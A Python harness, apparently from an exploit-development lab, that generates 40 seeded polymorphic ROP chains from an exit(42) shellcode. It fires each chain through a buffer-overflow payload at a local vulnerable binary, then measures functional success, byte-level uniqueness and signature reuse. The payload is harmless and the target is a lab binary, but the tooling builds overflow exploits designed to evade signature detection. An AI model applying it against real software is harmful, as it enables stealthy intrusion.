"""
M8 (continued): polymorphism verification/evaluation harness for
shellcode_to_rop against exit_demo.py's exit(42) shellcode -- the second
of M4's two existing test shellcodes, deliberately different from the
execve one (different syscall, no memory writes, single inc instead of
eleven), to check polymorphism holds up on a differently-shaped chain too.
"""
import hashlib
import os
import random
import shutil
import tempfile

from pwn import process

from offset_finder import find_offset
from exit_demo import build_exit_shellcode, EXIT_CODE_WORD
from shellcode_to_rop import shellcode_to_rop
from execve_chain import ChainError

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BINARY = os.path.abspath(os.path.join(SCRIPT_DIR, '..', 'targets', 'vuln3-32'))
N = 40


def run_payload(payload):
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        local_binary = os.path.join(scratch_dir, os.path.basename(BINARY))
        shutil.copy(BINARY, local_binary)
        os.chmod(local_binary, 0o755)
        os.chdir(scratch_dir)
        with open('variant_payload', 'wb') as f:
            f.write(payload)
        p = process([local_binary, 'variant_payload'])
        try:
            p.recvall(timeout=2)
        except EOFError:
            pass
        code = p.poll()
        crash_info = None
        if code is not None and code < 0:
            try:
                core = p.corefile
                crash_info = (core.eip, core.fault_addr)
            except Exception:
                crash_info = None
        p.close()
        return code, crash_info
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


def main():
    offset = find_offset(BINARY)
    print(f"offset = {offset}")
    shellcode = build_exit_shellcode(EXIT_CODE_WORD)
    print(f"shellcode fixed across all seeds: {len(shellcode)} bytes")

    chains = []
    for seed in range(N):
        rng = random.Random(seed)
        try:
            chain = shellcode_to_rop(BINARY, shellcode, rng=rng)
        except ChainError as e:
            print(f"seed {seed}: ChainError: {e}")
            continue
        chains.append((seed, chain))

    hashes = {}
    signature = chains[0][1][:8] if chains else b''
    signature_hits = 0
    success_count = 0

    for seed, chain in chains:
        h = hashlib.sha256(chain).hexdigest()
        hashes.setdefault(h, []).append(seed)

        if signature in chain:
            signature_hits += 1

        payload = b'A' * offset + chain
        code, crash_info = run_payload(payload)
        ok = (code == 42)
        success_count += int(ok)
        tag = 'OK' if ok else f'FAILED (code={code})'
        crash_str = f"  EIP=0x{crash_info[0]:08x} fault=0x{crash_info[1]:08x}" if crash_info else ""
        print(f"seed {seed:3d}: chain={len(chain):4d} bytes  hash={h[:12]}  {tag}{crash_str}")

    print()
    print(f"{len(chains)} variants generated")
    print(f"{len(hashes)}/{len(chains)} distinct byte-level variants")
    print(f"{success_count}/{len(chains)} functionally correct (exit code 42)")
    print(f"variant #1's first-8-bytes window reappears in "
          f"{signature_hits}/{len(chains)} variants (including itself)")


if __name__ == '__main__':
    main()
